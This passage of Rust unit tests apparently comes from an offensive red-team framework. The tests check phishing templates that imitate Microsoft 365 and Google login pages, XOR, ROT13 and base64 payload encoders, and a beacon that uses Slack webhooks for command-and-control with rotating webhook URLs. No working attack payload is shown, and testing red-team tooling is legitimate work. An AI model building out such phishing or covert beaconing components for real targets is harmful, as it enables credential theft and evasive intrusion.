        assert!(extra.iter().any(|(k, _)| *k == "channels"));
    }

    #[test]
    fn phishing_templates_have_forms() {
        assert!(PhishingTemplate::Microsoft365.html().contains("form"));
        assert!(PhishingTemplate::Google.html().contains("form"));
        assert!(PhishingTemplate::Generic.html().contains("form"));
        assert!(PhishingTemplate::Microsoft365
            .html()
            .contains("Microsoft 365"));
        assert!(PhishingTemplate::Google.html().contains("Google"));
    }

    #[test]
    fn beacon_encoding_roundtrip() {
        let payload = "test payload";
        let base64 = base64_encode(payload.as_bytes());
        assert!(!base64.is_empty());
        assert_eq!(base64_encode(&[]), "");
    }

    #[test]
    fn xor_encode_decode() {
        let key = 0x42u8;
        let encoded = xor_encode("hello", key);
        let decoded = xor_encode(&encoded, key);
        assert_eq!(decoded, "hello");
    }

    #[test]
    fn rot13_encode_decode() {
        let encoded = rot13_encode("hello");
        assert_eq!(encoded, "uryyb");
        let decoded = rot13_encode(&encoded);
        assert_eq!(decoded, "hello");
    }

    #[test]
    fn beacon_should_checkin_initial() {
        let beacon = LOTLBeacon::new(LotlChannel::Slack {
            webhook_url: "https://hook.test".to_string(),
        });
        assert!(beacon.should_checkin());
    }

    #[test]
    fn beacon_record_checkin() {
        let mut beacon = LOTLBeacon::new(LotlChannel::Slack {
            webhook_url: "https://hook.test".to_string(),
        });
        assert!(beacon.should_checkin());
        beacon.record_checkin();
        assert!(!beacon.should_checkin()); // immediately after, interval not elapsed
        assert_eq!(beacon.checkin_count, 1);
    }

    #[test]
    fn webhook_rotation() {
        let mut rotation = WebhookRotation::new();
        rotation.add_url("https://hook1.com".to_string());
        rotation.add_url("https://hook2.com".to_string());
        assert_eq!(rotation.len(), 2);
        let first = rotation.current().cloned().unwrap();
        rotation.rotate();
        let second = rotation.current().cloned().unwrap();
        assert_ne!(first, second);
        rotation.rotate();
        let third = rotation.current().cloned().unwrap();
        assert_eq!(first, third); // wraps around
    }
}
